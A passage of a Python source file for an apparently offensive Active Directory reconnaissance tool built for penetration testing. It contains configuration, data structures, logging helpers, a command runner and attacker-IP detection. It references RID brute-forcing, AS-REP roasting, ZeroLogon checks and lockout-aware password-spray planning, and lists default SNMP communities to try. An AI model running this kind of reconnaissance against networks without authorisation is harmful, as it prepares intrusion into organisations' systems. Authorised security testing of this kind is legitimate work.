#!/usr/bin/env python3
"""
╔══════════════════════════════════════════════════════════════╗
║         AD-VAPT — AUTONOMOUS RECON ENGINE  v6.10            ║
║  Recon-only. Kill-chain phases come later.                  ║
║                                                              ║
║  FIXES IN v6.10:                                            ║
║   + threading import added (NameError in bg crack thread)   ║
║   + LDAP signing parser: signing:None → not required        ║
║     (channel binding:No TLS cert also parsed correctly)     ║
║   + RPC endpoint dump uses venv python3 + rpcdump.py        ║
║     (system impacket-rpcdump was broken v0.10.x → 0 results)║
║   + Coercion EFS check also uses venv python                ║
║                                                              ║
║  FIXES IN v6.6:                                             ║
║   + HTTP 405 added to excluded codes in web discovery       ║
║                                                              ║
║  FIXES IN v6.5:                                             ║
║   + Catch-all filter works when root fetch times out        ║
║   + RID brute skips all hosts once first DC returns list    ║
║   + stdout flush after coercion prevents output bleed       ║
║                                                              ║
║  FIXES IN v6.4:                                             ║
║   + Cloud DNS names blacklisted from domain election        ║
║   + krbtgt/Guest filtered from valid_users in rid_brute     ║
║   + Catch-all threshold >1000B                              ║
║   + Samba/Unix hosts classified as LINUX not UNKNOWN        ║
║   + ZeroLogon timeout 30s → 60s                             ║
║                                                              ║
║  FIXES IN v6.3:                                             ║
║   + Lockout "None" parsed as disabled=0                     ║
║   + Web catch-all filter via content-length comparison      ║
║   + ZeroLogon uses zerologon_tester.py, nxc as fallback     ║
║                                                              ║
║  FIXES IN v6.2:                                             ║
║   + Lockout "Not Set" parsed as disabled=0                  ║
║   + Machine accounts ($) stripped from valid_users          ║
║   + krbtgt/Guest filtered before AS-REP roasting            ║
║   + ZeroLogon timeout shown as INCONCLUSIVE not "not found" ║
║   + disabled_accounts.txt excludes machine accounts         ║
║                                                              ║
║  FIXES IN v6.1:                                             ║
║   + ipv6_discovery split: sweep at 2b, DC check at 4b       ║
║   + --resume re-runs steps instead of skipping them         ║
║                                                              ║
║  FIXES IN v6.0:                                             ║
║   + Step 2b (IPv6) runs after host discovery                ║
║   + Step 6a (impacket) runs before Step 6 (SMB)             ║
║   + Added save_checkpoint after adcs_enum (Step 9)          ║
║   + Removed dead code in build_getnpusers_cmd               ║
║   + Removed dead loop in find_working_impacket              ║
║   + Removed redundant ensure_impacket in kerberos_enum      ║
║   + Fixed misleading comment on linux_enum in main          ║
║   + Fixed dead isinstance branch in web_discovery           ║
╚══════════════════════════════════════════════════════════════╝

Usage:
    python3 recon.py                                    # auto-detect subnet
    python3 recon.py 192.168.132.0/24                   # specify subnet
    python3 recon.py 192.168.132.0/24 --opsec stealth   # stealth mode
    python3 recon.py 192.168.132.0/24 --iface tun0      # specify interface
    python3 recon.py 192.168.132.0/24 --resume ./recon_output/prev_run/
    python3 recon.py 192.168.132.0/24 --config config.yaml
"""

from __future__ import annotations

import argparse
import glob
import ipaddress
import json
import logging
import os
import random
import re
import shlex
import shutil
import socket
import subprocess
import sys
import threading
import time
from concurrent.futures import ThreadPoolExecutor, as_completed
from dataclasses import dataclass, field, asdict
from datetime import datetime
from enum import Enum, auto
from pathlib import Path
from typing import Optional, Dict, List, Set, Tuple, Any, Callable, Union

# Try to import optional dependencies
try:
    from tqdm import tqdm
    HAS_TQDM = True
except ImportError:
    HAS_TQDM = False

try:
    import yaml
    HAS_YAML = True
except ImportError:
    HAS_YAML = False


# ═══════════════════════════════════════════════════════════════════════════
#  CONFIGURATION CONSTANTS
# ═══════════════════════════════════════════════════════════════════════════

OUTPUT_DIR = "./recon_output"
PING_THREADS = 50
PORT_THREADS = 30
CONN_TIMEOUT = 3
DEFAULT_TIMEOUT = 120

# Recon artifact contract (for later OODA phases)
OBSERVE_FILENAME = "OBSERVE.json"

# Security: Expected null session errors (immutable for performance)
EXPECTED_NULL_SESSION_ERRORS: frozenset = frozenset([
    "status_access_denied",
    "status_logon_failure",
    "status_no_logon_servers",
    "nt_status_access_denied",
    "nt_status_logon_failure",
    "lsad sessionerror",
    "smb sessionerror",
])

# Known FQDN TLDs for domain detection
FQDN_TLDS: frozenset = frozenset([
    ".local", ".com", ".net", ".org", ".lan", ".corp",
    ".internal", ".ad", ".domain", ".int", ".home", ".test",
])

# Cloud provider internal DNS — not real AD domains.
# Samba boxes on EC2/Azure/GCP report these, poisoning the domain election.
CLOUD_INTERNAL_PATTERNS: tuple = (
    "compute.internal",        # AWS EC2
    "ec2.internal",            # AWS EC2 us-east-1
    "amazonaws.com",           # AWS general
    "cloudapp.azure.com",      # Azure
    "internal.cloudapp.net",   # Azure internal
    "googleusercontent.com",   # GCP
    "google.internal",         # GCP internal
    "c.googleusercontent.com", # GCP compute
)

# SNMP communities to try
SNMP_COMMUNITIES: tuple = (
    "public", "private", "manager", "community", "snmp",
    "internal", "default", "cisco", "admin", "monitor",
)

# Web ports to scan
WEB_PORTS: tuple = (80, 443, 8080, 8443, 4443, 7443, 8888, 9443)


# ═══════════════════════════════════════════════════════════════════════════
#  ENUMS AND DATACLASSES
# ═══════════════════════════════════════════════════════════════════════════

class OpsecLevel(Enum):
    """OPSEC profile levels for different engagement types."""
    NOISY = auto()
    NORMAL = auto()
    STEALTH = auto()


class HostRole(Enum):
    """Classification of host types in the network."""
    DC = "DC"
    GC_DC = "GC/DC"
    SERVER = "SERVER"
    WORKSTATION = "WORKSTATION"
    LINUX = "LINUX"
    UNKNOWN = "UNKNOWN"


class Severity(Enum):
    """Finding severity levels."""
    CRITICAL = "CRITICAL"
    HIGH = "HIGH"
    MEDIUM = "MEDIUM"
    LOW = "LOW"
    INFO = "INFO"


@dataclass
class OpsecProfile:
    """OPSEC profile configuration for controlling scan behavior."""
    name: str
    delay: float
    jitter: float
    randomize: bool
    max_threads: int
    skip_tools: Set[str]
    cme_verbose: bool
    description: str

    @classmethod
    def noisy(cls) -> 'OpsecProfile':
        return cls(
            name="noisy",
            delay=0,
            jitter=0,
            randomize=False,
            max_threads=PORT_THREADS,
            skip_tools=set(),
            cme_verbose=True,
            description="Full speed — CTF / isolated lab"
        )

    @classmethod
    def normal(cls) -> 'OpsecProfile':
        return cls(
            name="normal",
            delay=0.5,
            jitter=0.5,
            randomize=True,
            max_threads=15,
            skip_tools=set(),
            cme_verbose=False,
            description="Balanced — internal pentest with notification"
        )

    @classmethod
    def stealth(cls) -> 'OpsecProfile':
        return cls(
            name="stealth",
            delay=3,
            jitter=2,
            randomize=True,
            max_threads=5,
            skip_tools={"kerbrute", "enum4linux", "enum4linux-ng"},
            cme_verbose=False,
            description="Slow and quiet — red team / assumed breach"
        )

    def should_skip_tool(self, tool_name: str) -> bool:
        """Check if a tool should be skipped based on profile."""
        return tool_name.lower() in {t.lower() for t in self.skip_tools}

    def get_sleep_time(self, base: Optional[float] = None) -> float:
        """Calculate sleep time with jitter."""
        delay = base if base is not None else self.delay
        return delay + random.uniform(0, self.jitter)

    def sleep(self, base: Optional[float] = None) -> None:
        """Apply OPSEC-appropriate sleep delay."""
        sleep_time = self.get_sleep_time(base)
        if sleep_time > 0:
            time.sleep(sleep_time)


@dataclass
class HostInfo:
    """Information about a discovered host."""
    ip: str
    hostname: str = ""
    role: HostRole = HostRole.UNKNOWN
    os: str = "Unknown"
    domain: str = ""
    ports: List[int] = field(default_factory=list)
    port_services: Dict[int, str] = field(default_factory=dict)
    signing: Optional[bool] = None
    rdns: str = ""

    def to_dict(self) -> Dict[str, Any]:
        """Convert to dictionary for JSON serialization."""
        return {
            "ip": self.ip,
            "hostname": self.hostname,
            "role": self.role.value,
            "os": self.os,
            "domain": self.domain,
            "ports": self.ports,
            "port_services": self.port_services,
            "signing": self.signing,
            "rdns": self.rdns,
        }

    @property
    def is_dc(self) -> bool:
        """Check if host is a domain controller."""
        return self.role in (HostRole.DC, HostRole.GC_DC)

    @property
    def has_smb(self) -> bool:
        """Check if SMB port is open."""
        return 445 in self.ports or 139 in self.ports


@dataclass
class PasswordPolicy:
    """AD password policy information for safe spraying."""
    min_length: Optional[int] = None
    lockout_threshold: Optional[int] = None
    observation_window: Optional[str] = None
    lockout_duration: Optional[str] = None
    max_age: Optional[str] = None
    source: Optional[str] = None

    @property
    def safe_spray_count(self) -> int:
        """Calculate safe number of spray attempts."""
        if self.lockout_threshold is None:
            return 0
        return max(1, self.lockout_threshold - 2)

    @property
    def is_unknown(self) -> bool:
        """Check if policy is unknown (risky for spraying)."""
        return self.lockout_threshold is None

    @property
    def is_disabled(self) -> bool:
        """Check if lockout is disabled."""
        return self.lockout_threshold == 0

    def to_dict(self) -> Dict[str, Any]:
        return asdict(self)


@dataclass
class NetworkMap:
    """Complete network map data structure."""
    domain: str = ""
    dcs: List[str] = field(default_factory=list)
    servers: List[str] = field(default_factory=list)
    workstations: List[str] = field(default_factory=list)
    linux: List[str] = field(default_factory=list)
    unknown: List[str] = field(default_factory=list)
    hosts: Dict[str, HostInfo] = field(default_factory=dict)
    valid_users: List[str] = field(default_factory=list)
    password_policy: Optional[PasswordPolicy] = None
    anon_ldap: bool = False
    impacket_verified: bool = False
    impacket_venv_path: Optional[str] = None
    vulns: Dict[str, Any] = field(default_factory=dict)
    coercion: Dict[str, Any] = field(default_factory=dict)
    web_hits: Dict[str, Any] = field(default_factory=dict)
    mitm6_conditions: Dict[str, Any] = field(default_factory=dict)
    # Recon-only: DNS/KDC verification (do not assume "first DC" is the KDC)
    kdc_hostnames: List[str] = field(default_factory=list)
    kdc_ips: List[str] = field(default_factory=list)
    dc_dns_status: Dict[str, Any] = field(default_factory=dict)
    verified_kdc_ip: str = ""
    # Recon-only: identity conflicts and per-DC facts
    dc_facts: Dict[str, Any] = field(default_factory=dict)
    identity_conflicts: List[Dict[str, Any]] = field(default_factory=list)

    def to_dict(self) -> Dict[str, Any]:
        """Convert to dictionary for JSON serialization."""
        return {
            "domain": self.domain,
            "DCs": self.dcs,
            "servers": self.servers,
            "workstations": self.workstations,
            "linux": self.linux,
            "unknown": self.unknown,
            "hosts": {ip: h.to_dict() for ip, h in self.hosts.items()},
            "valid_users": self.valid_users,
            "password_policy": self.password_policy.to_dict() if self.password_policy else None,
            "anon_ldap": self.anon_ldap,
            "impacket_verified": self.impacket_verified,
            "impacket_venv_path": self.impacket_venv_path,
            "vulns": self.vulns,
            "coercion": self.coercion,
            "web_hits": self.web_hits,
            "mitm6_conditions": self.mitm6_conditions,
            "kdc_hostnames": self.kdc_hostnames,
            "kdc_ips": self.kdc_ips,
            "dc_dns_status": self.dc_dns_status,
            "verified_kdc_ip": self.verified_kdc_ip,
            "dc_facts": self.dc_facts,
            "identity_conflicts": self.identity_conflicts,
        }

    def add_host(self, host: HostInfo) -> None:
        """Add a host to the network map and categorize it."""
        self.hosts[host.ip] = host
        if host.role in (HostRole.DC, HostRole.GC_DC):
            if host.ip not in self.dcs:
                self.dcs.append(host.ip)
        elif host.role == HostRole.SERVER:
            if host.ip not in self.servers:
                self.servers.append(host.ip)
        elif host.role == HostRole.WORKSTATION:
            if host.ip not in self.workstations:
                self.workstations.append(host.ip)
        elif host.role == HostRole.LINUX:
            if host.ip not in self.linux:
                self.linux.append(host.ip)
        else:
            if host.ip not in self.unknown:
                self.unknown.append(host.ip)

    @property
    def total_hosts(self) -> int:
        return len(self.hosts)

    @property
    def dc_ip(self) -> Optional[str]:
        return self.dcs[0] if self.dcs else None


@dataclass
class ReconContext:
    """Context object holding all state for a recon run."""
    attacker_ip: str = ""
    attacker_ipv6: str = ""
    interface: str = "eth0"
    opsec: OpsecProfile = field(default_factory=OpsecProfile.noisy)
    network_map: NetworkMap = field(default_factory=NetworkMap)
    output_dir: Path = field(default_factory=lambda: Path(OUTPUT_DIR))
    subnet: str = ""
    start_time: datetime = field(default_factory=datetime.now)
    skipped_steps: Set[str] = field(default_factory=set)
    capabilities: Dict[str, bool] = field(default_factory=dict)

    def get_output_path(self, *parts: str) -> Path:
        """Get a path within the output directory."""
        path = self.output_dir.joinpath(*parts)
        path.parent.mkdir(parents=True, exist_ok=True)
        return path


# ═══════════════════════════════════════════════════════════════════════════
#  LOGGING SETUP
# ═══════════════════════════════════════════════════════════════════════════

# Color codes
class Colors:
    R = "\033[0;31m"    # Red
    G = "\033[0;32m"    # Green
    Y = "\033[1;33m"    # Yellow
    B = "\033[0;34m"    # Blue
    C = "\033[0;36m"    # Cyan
    M = "\033[0;35m"    # Magenta
    W = "\033[1;37m"    # White
    DIM = "\033[2m"     # Dim
    NC = "\033[0m"      # Reset


class ColoredFormatter(logging.Formatter):
    """Custom formatter with color support for terminal output."""

    LEVEL_COLORS = {
        'DEBUG': Colors.DIM,
        'INFO': Colors.G,
        'WARNING': Colors.Y,
        'ERROR': Colors.R,
        'CRITICAL': Colors.R,
    }

    def format(self, record: logging.LogRecord) -> str:
        color = self.LEVEL_COLORS.get(record.levelname, '')
        record.levelname = f"{color}{record.levelname}{Colors.NC}"
        return super().format(record)


def setup_logging(verbose: bool = False, log_file: Optional[Path] = None) -> logging.Logger:
    """Setup logging with colored output."""
    logger = logging.getLogger('advapt')
    logger.setLevel(logging.DEBUG if verbose else logging.INFO)
    logger.handlers.clear()  # Clear existing handlers

    # Console handler with colors
    console = logging.StreamHandler()
    console.setLevel(logging.DEBUG if verbose else logging.INFO)
    console.setFormatter(ColoredFormatter('%(message)s'))
    logger.addHandler(console)

    # File handler (no colors)
    if log_file:
        log_file.parent.mkdir(parents=True, exist_ok=True)
        file_handler = logging.FileHandler(log_file)
        file_handler.setLevel(logging.DEBUG)
        file_handler.setFormatter(logging.Formatter(
            '%(asctime)s - %(levelname)s - %(message)s'
        ))
        logger.addHandler(file_handler)

    return logger


# Global logger instance
logger = logging.getLogger('advapt')


# ═══════════════════════════════════════════════════════════════════════════
#  DISPLAY HELPERS
# ═══════════════════════════════════════════════════════════════════════════

def _use_utf8_console() -> None:
    """Make stdout/stderr UTF-8 so the banner's box-drawing survives Windows.

    A cp1252 console cannot encode `╔` or `▓`, and `print` raises rather than
    degrading — so on Windows this used to kill the process at the first banner,
    before argparse, which made `recon.py --help` a traceback and the engine
    unrunnable outside a UTF-8 terminal.

    Switching the *codec* is the fix; `errors="replace"` is insurance rather
    than the load-bearing part. Everything the banner prints is valid Unicode,
    so a UTF-8 stream never rejects it — verified, not assumed. The flag matters
    only for text sourced from elsewhere (a tool's output, a discovered domain
    name), where degrading one unmappable character beats killing the run.

    A no-op wherever the stream is already UTF-8, so the Linux/Kali deployment
    is unaffected. `reconfigure` is 3.7+; the guard keeps the startup path safe
    if the streams have been replaced by something that lacks it.
    """
    for stream in (sys.stdout, sys.stderr):
        try:
            stream.reconfigure(encoding="utf-8", errors="replace")
        except (AttributeError, ValueError, OSError):
            pass  # detached, closed, or not a TextIOWrapper — nothing to do


def banner() -> None:
    """Display the tool banner."""
    _use_utf8_console()
    import re as _re
    _m = _re.search(r"AUTONOMOUS RECON ENGINE\s+(v[\d.]+)", __doc__ or "")
    _ver = _m.group(1) if _m else "v6.0"
    print(f"""
{Colors.R}╔══════════════════════════════════════════════════════════════╗
║  {Colors.W}▓▓  AD-VAPT AUTONOMOUS RECON ENGINE  {_ver}  ▓▓{Colors.R}              ║
║  {Colors.Y}Zero Input — Subnet In, Full AD Map Out{Colors.R}                    ║
║  {Colors.C}OODA Loop — Phase 1: OBSERVE{Colors.R}                               ║
╚══════════════════════════════════════════════════════════════╝{Colors.NC}
""")


def capability_matrix() -> Dict[str, bool]:
    """Detect external tool availability (Kali-friendly, recon-only)."""
    tools = [
        "nmap", "nbtscan", "arp-scan", "nxc", "rpcclient", "enum4linux-ng",
        "ldapsearch", "dig", "host", "curl", "openssl", "kerbrute", "hashcat",
        "certipy", "certipy-ad", "snmpwalk", "smbclient", "smbmap", "dnsrecon",
        "ip", "ping", "ping6", "nc", "ssh",
    ]
    out: Dict[str, bool] = {}
    for t in tools:
        out[t] = shutil.which(t) is not None
    return out


def print_capabilities(caps: Dict[str, bool]) -> None:
    """Print a compact capabilities table."""
    section("CAPABILITIES (Tooling Detected)")
    present = [k for k, v in caps.items() if v]
    missing = [k for k, v in caps.items() if not v]
    info(f"Present : {Colors.W}{len(present)}{Colors.NC}")
    info(f"Missing : {Colors.W}{len(missing)}{Colors.NC}")
    # Keep output short; full details go to file via OBSERVE.json
    dim("Key tools: " + ", ".join([t for t in ["nmap", "nxc", "ldapsearch", "dig", "rpcclient", "enum4linux-ng"] if caps.get(t)]))


def section(title: str) -> None:
    """Print a section header."""
    print(f"\n{Colors.C}╔{'═' * 58}╗\n║{Colors.NC}  {Colors.W}{title:<56}{Colors.NC}{Colors.C}║\n╚{'═' * 58}╝{Colors.NC}")


def subsection(title: str) -> None:
    """Print a subsection header."""
    print(f"\n  {Colors.Y}┌─ {title} {'─' * max(0, 50 - len(title))}┐{Colors.NC}")


def info(msg: str) -> None:
    """Print an info message."""
    print(f"  {Colors.G}[+]{Colors.NC} {msg}")


def warn(msg: str) -> None:
    """Print a warning message."""
    print(f"  {Colors.Y}[!]{Colors.NC} {msg}")


def error(msg: str) -> None:
    """Print an error message."""
    print(f"  {Colors.R}[✗]{Colors.NC} {msg}")


def dim(msg: str) -> None:
    """Print a dimmed message."""
    print(f"  {Colors.DIM}{msg}{Colors.NC}")


def found(msg: str) -> None:
    """Print a found message."""
    print(f"  {Colors.G}[FOUND]{Colors.NC} {Colors.W}{msg}{Colors.NC}")


def finding(severity: Severity, msg: str) -> None:
    """Print a finding with severity level."""
    colors = {
        Severity.CRITICAL: Colors.R,
        Severity.HIGH: Colors.Y,
        Severity.MEDIUM: Colors.M,
        Severity.LOW: Colors.B,
        Severity.INFO: Colors.G,
    }
    bars = {
        Severity.CRITICAL: 5,
        Severity.HIGH: 4,
        Severity.MEDIUM: 3,
        Severity.LOW: 2,
        Severity.INFO: 1,
    }
    c = colors.get(severity, '')
    bar = '█' * bars.get(severity, 1)
    print(f"  {c}[{severity.value:<8}] {bar}{Colors.NC} {msg}")


def lockout_warning(policy: PasswordPolicy) -> None:
    """Display lockout policy warning."""
    if policy.is_unknown:
        warn("Password policy UNKNOWN — do not spray until policy is confirmed")
        warn("Risk of account lockout if you proceed with spray attacks")
        return

    if policy.is_disabled:
        info("Lockout threshold = 0 (DISABLED) — unlimited password spray possible")
        return

    print(f"""
  {Colors.R}╔══════════════════════════════════════════════════════════╗
  ║  ⚠  LOCKOUT POLICY DETECTED — READ BEFORE SPRAYING      ║
  ╠══════════════════════════════════════════════════════════╣
  ║  Threshold  : {str(policy.lockout_threshold) + ' attempts':<42}║
  ║  Obs Window : {str(policy.observation_window or 'Unknown'):<42}║
  ║  Lockout    : {str(policy.lockout_duration or 'Unknown'):<42}║
  ╠══════════════════════════════════════════════════════════╣
  ║  SAFE SPRAY : MAX {policy.safe_spray_count} attempts per user             ║
  ╚══════════════════════════════════════════════════════════╝{Colors.NC}
""")


# ═══════════════════════════════════════════════════════════════════════════
#  SECURITY HELPERS
# ═══════════════════════════════════════════════════════════════════════════

def safe_cmd_arg(arg: str) -> str:
    """Safely escape a command argument to prevent injection."""
    return shlex.quote(str(arg))


def is_expected_auth_failure(text: Optional[str]) -> bool:
    """Check if the error text matches expected authentication failures."""
    if not text:
        return False
    t = text.lower()
    return any(x in t for x in EXPECTED_NULL_SESSION_ERRORS)


NON_INTERACTIVE = False


def safe_input(prompt: str, default: str = "") -> str:
    """input() that cannot hang a non-interactive run.

    recon is spawned by the dashboard with piped stdin, so the two input()
    calls in main() would block on a read that never gets a writer — the run
    hangs until the HTTP request times out rather than failing. Anything that
    cannot be read now falls back to ``default``; --non-interactive skips the
    prompt entirely.
    """
    if NON_INTERACTIVE:
        return default
    try:
        if not sys.stdin or not sys.stdin.isatty():
            return default
        return input(prompt).strip()
    except (EOFError, OSError, KeyboardInterrupt):
        return default


def sanitize_for_log(text: str, max_len: int = 200) -> str:
    """Sanitize text for logging (remove potential secrets).

    This used to cover only the ``-p`` / ``password=`` spellings, while the two
    attack phases also redact the impacket-style forms. Everything recon writes
    to stdout is captured verbatim into ``PhaseRun.rawOutput`` and persisted to
    SQLite, so the narrower set was a real gap: a recon log line carrying
    ``user:pass@host`` or a 32-hex NT hash was stored in the clear. The patterns
    below are the union of both implementations.
    """
    patterns = [
        (r"(--password[=\s]+)[\'\"]?([^\'\"\s]+)[\'\"]?", r"\1[REDACTED]"),
        (r"([\w.\\-]+)[:%](.+?)@((?:\d{1,3}\.){3}\d{1,3}|[\w-]+(?:\.[\w-]+)+)",
         r"\1:[REDACTED]@\3"),
        (r"\b[a-fA-F0-9]{32}\b", "[HASH-REDACTED]"),
        (r"(-p\s+)[\'\"][^\'\"]+[\'\"]", r"\1[REDACTED]"),
        (r"(-p\s+)\S+", r"\1[REDACTED]"),
        (r"(password[=:]\s*)\S+", r"\1[REDACTED]"),
        (r"(pass[=:]\s*)\S+", r"\1[REDACTED]"),
    ]
    result = text
    for pattern, replacement in patterns:
        result = re.sub(pattern, replacement, result, flags=re.IGNORECASE)
    return result[:max_len]


# ═══════════════════════════════════════════════════════════════════════════
#  CHECKPOINT / RESUME
# ═══════════════════════════════════════════════════════════════════════════

def save_checkpoint(step_name: str, ctx: ReconContext) -> None:
    """Save current progress to checkpoint file."""
    checkpoint = {
        "step": step_name,
        "timestamp": datetime.now().isoformat(),
        "network_map": ctx.network_map.to_dict(),
        "subnet": ctx.subnet,
        "attacker_ip": ctx.attacker_ip,
        "interface": ctx.interface,
    }
    checkpoint_path = ctx.get_output_path(".checkpoint.json")
    checkpoint_path.write_text(json.dumps(checkpoint, indent=2))


def load_checkpoint(out: Path) -> Tuple[Optional[str], NetworkMap]:
    """Load previous checkpoint if exists."""
    cp = out / ".checkpoint.json"
    if not cp.exists():
        return None, NetworkMap()

    try:
        data = json.loads(cp.read_text())
        warn(f"Resuming from step '{data['step']}' saved at {data['timestamp']}")

        nm_dict = data.get("network_map", {})
        network_map = NetworkMap()
        network_map.domain = nm_dict.get("domain", "")
        network_map.dcs = nm_dict.get("DCs", [])
        network_map.servers = nm_dict.get("servers", [])
        network_map.workstations = nm_dict.get("workstations", [])
        network_map.linux = nm_dict.get("linux", [])
        network_map.unknown = nm_dict.get("unknown", [])
        network_map.valid_users = nm_dict.get("valid_users", [])
        network_map.anon_ldap = nm_dict.get("anon_ldap", False)
        network_map.impacket_verified = nm_dict.get("impacket_verified", False)
        network_map.impacket_venv_path = nm_dict.get("impacket_venv_path")
        network_map.vulns = nm_dict.get("vulns", {})
        network_map.coercion = nm_dict.get("coercion", {})
        network_map.web_hits = nm_dict.get("web_hits", {})
        network_map.mitm6_conditions = nm_dict.get("mitm6_conditions", {})

        # Reconstruct hosts
        for ip, h_dict in nm_dict.get("hosts", {}).items():
            host = HostInfo(
                ip=ip,
                hostname=h_dict.get("hostname", ""),
                role=HostRole(h_dict.get("role", "UNKNOWN")),
                os=h_dict.get("os", "Unknown"),
                domain=h_dict.get("domain", ""),
                ports=h_dict.get("ports", []),
                port_services=h_dict.get("port_services", {}),
                signing=h_dict.get("signing"),
                rdns=h_dict.get("rdns", ""),
            )
            network_map.hosts[ip] = host

        # Reconstruct password policy
        pp_dict = nm_dict.get("password_policy")
        if pp_dict:
            network_map.password_policy = PasswordPolicy(**pp_dict)

        return data["step"], network_map

    except Exception as e:
        warn(f"Checkpoint corrupt: {e} — starting fresh")
        return None, NetworkMap()


# ═══════════════════════════════════════════════════════════════════════════
#  ATTACKER IP DETECTION
# ═══════════════════════════════════════════════════════════════════════════

@dataclass
class InterfaceInfo:
    """Network interface information."""
    name: str
    ipv4: Optional[str] = None
    ipv6: Optional[str] = None


def detect_attacker_ip(preferred_iface: Optional[str] = None) -> Tuple[str, str, str]:
    """
    Detect attacker's IP addresses.

    Returns:
        Tuple of (ipv4, ipv6, interface_name)
    """
    interfaces_to_try = []
    if preferred_iface:
        interfaces_to_try.append(preferred_iface)
    interfaces_to_try.extend(["tun0", "tun1", "tap0", "eth0", "eth1", "ens33", "ens32"])

    try:
        result = subprocess.run(
            ["ip", "addr", "show"],
            capture_output=True,
            text=True,
            timeout=10
        )
        out = result.stdout
    except (subprocess.TimeoutExpired, FileNotFoundError) as e:
        warn(f"Failed to get interface info: {e}")
        return "ATTACKER_IP", "", "unknown"

    iface_ips: Dict[str, InterfaceInfo] = {}
    current_if = None

    for line in out.split("\n"):
        m = re.match(r"^\d+: ([\w@.-]+):", line)
        if m:
            current_if = m.group(1).split("@")[0]
            iface_ips[current_if] = InterfaceInfo(name=current_if)
            continue

        if current_if and current_if in iface_ips:
            m4 = re.search(r"inet (\d+\.\d+\.\d+\.\d+)/", line)
            if m4 and not m4.group(1).startswith("127."):
                iface_ips[current_if].ipv4 = m4.group(1)

            m6 = re.search(r"inet6 ([\da-f:]+)/\d+ scope global", line)
            if m6:
                iface_ips[current_if].ipv6 = m6.group(1)

    for iname in interfaces_to_try:
        if iname in iface_ips and iface_ips[iname].ipv4:
            info(f"Attacker IP : {Colors.W}{iface_ips[iname].ipv4}{Colors.NC}  (iface: {iname})")
            if iface_ips[iname].ipv6:
                info(f"Attacker IPv6: {Colors.W}{iface_ips[iname].ipv6}{Colors.NC}")
            return iface_ips[iname].ipv4, iface_ips[iname].ipv6 or "", iname

    # Fallback to any non-loopback interface
    for iname, info_obj in iface_ips.items():
        if info_obj.ipv4 and not iname.startswith("lo"):
            warn(f"Could not find preferred interface — using {iname}: {info_obj.ipv4}")
            return info_obj.ipv4, info_obj.ipv6 or "", iname

    warn("Could not auto-detect attacker IP — some commands may have placeholders")
    return "ATTACKER_IP", "", "eth0"


# ═══════════════════════════════════════════════════════════════════════════
#  DOMAIN HELPERS
# ═══════════════════════════════════════════════════════════════════════════

def is_fqdn(name: str) -> bool:
    """Check if a name is a fully qualified domain name."""
    if not name or "." not in name:
        return False
    return any(name.lower().strip().endswith(t) for t in FQDN_TLDS)


def best_domain(candidates: List[str]) -> str:
    """Select the best domain from a list of candidates.
    Cloud provider internal names are stripped before voting.
    """
    candidates = [c.strip() for c in candidates if c and c.strip()]
    if not candidates:
        return ""

    clean = [c for c in candidates if not any(p in c.lower() for p in CLOUD_INTERNAL_PATTERNS)]
    if not clean:
        warn("All domain candidates look like cloud-internal names — using raw list")
        clean = candidates

    fqdns = [c for c in clean if is_fqdn(c)]
    shorts = [c for c in clean if not is_fqdn(c)]

    if fqdns:
        winner = max(set(fqdns), key=fqdns.count)
        info(f"Domain elected (FQDN, {fqdns.count(winner)}/{len(fqdns)} votes): {Colors.W}{winner}{Colors.NC}")
        return winner

    if shorts:
        winner = max(set(shorts), key=shorts.count)
        warn(f"No FQDN found — using NetBIOS name '{winner}'")
        return winner

    return ""


def parse_cme_line(line: str) -> Optional[Dict[str, Any]]:
    """Parse a nxc SMB output line."""
    if "SMB" not in line or "(name:" not in line:
        return None

    result: Dict[str, Any] = {}

    m = re.search(r"\(name:([^)]+)\)", line, re.I)
    result["hostname"] = m.group(1).strip() if m else ""

    m = re.search(r"\(domain:([^)]+)\)", line, re.I)
    result["domain"] = m.group(1).strip() if m else ""

    m = re.search(r"\(signing:(true|false)\)", line, re.I)
    result["signing"] = (m.group(1).lower() == "true") if m else None

    m = re.search(r"\[\*\]\s+(Windows[^(]+?)\s+\(name:", line, re.I)
    result["os"] = m.group(1).strip() if m else ""

    return result


# ═══════════════════════════════════════════════════════════════════════════
#  TOOL RUNNER (SECURE)
# ═══════════════════════════════════════════════════════════════════════════

class CmdResult(str):
    """Command output that also remembers how the command ended.

    Same rationale as the attack phases: recon's parsers key off substrings, so
    a tool that failed to run and a tool that ran and reported nothing look
    identical. ``returncode`` was never inspected here either.

    Subclasses ``str`` so all 74 existing call sites keep working unchanged;
    read ``.ok`` where the distinction matters.
    """

    __slots__ = ('returncode', 'timed_out', 'error')

    def __new__(cls, text: str, returncode=None, timed_out: bool = False,
                error: Optional[str] = None):
        obj = super().__new__(cls, text)
        obj.returncode = returncode
        obj.timed_out = timed_out
        obj.error = error
        return obj

    @property
    def ok(self) -> bool:
        return self.returncode == 0 and not self.timed_out and self.error is None

    @property
    def failure(self) -> Optional[str]:
        if self.timed_out:
            return 'timed out'
        if self.error is not None:
            return self.error
        if self.returncode not in (0, None):
            return f'exit {self.returncode}'
        return None


def run_cmd(
    cmd: str,
    timeout: int = DEFAULT_TIMEOUT,
    quiet: bool = False,
    save_to: Optional[Union[str, Path]] = None,
    max_lines: int = 60,
    ctx: Optional[ReconContext] = None,
) -> str:
    """
    Execute a shell command with security considerations.

    Args:
        cmd: Command string to execute
        timeout: Maximum execution time in seconds
        quiet: Suppress output to console
        save_to: Path to save output
        max_lines: Maximum lines to display
        ctx: ReconContext for OPSEC delays

    Returns:
        Command output as string
    """
    # Apply OPSEC delay if context provided
    if ctx:
        ctx.opsec.sleep()

    if not quiet:
        display_cmd = sanitize_for_log(cmd)
        print(f"\n  {Colors.DIM}$ {display_cmd}{Colors.NC}")

    try:
        result = subprocess.run(
            cmd,
            shell=True,  # Required for complex piped commands
            capture_output=True,
            text=True,
            timeout=timeout,
        )
        output = (result.stdout or "") + (result.stderr or "")

        if not quiet and output.strip():
            lines = output.strip().split("\n")
            for line in lines[:max_lines]:
                print(f"    {Colors.DIM}{line}{Colors.NC}")
            if len(lines) > max_lines:
                print(f"    {Colors.DIM}... +{len(lines) - max_lines} more lines (see file){Colors.NC}")

        if save_to:
            save_path = Path(save_to)
            save_path.parent.mkdir(parents=True, exist_ok=True)
            save_path.write_text(output, errors="ignore")

        return CmdResult(output, returncode=result.returncode)

    except subprocess.TimeoutExpired:
        warn(f"Timeout ({timeout}s): {cmd[:80]}")
        return CmdResult("", returncode=None, timed_out=True)
    except Exception as e:
        # The old `except subprocess.CalledProcessError` branch here was
        # unreachable: subprocess.run is called without check=True, so it never
        # raises that. A non-zero exit was silently indistinguishable from
        # success, which is the whole problem CmdResult exists to fix.
        error(f"Command error: {e}")
        return CmdResult("", returncode=None, error=str(e))


def tool_exists(name: str) -> bool:
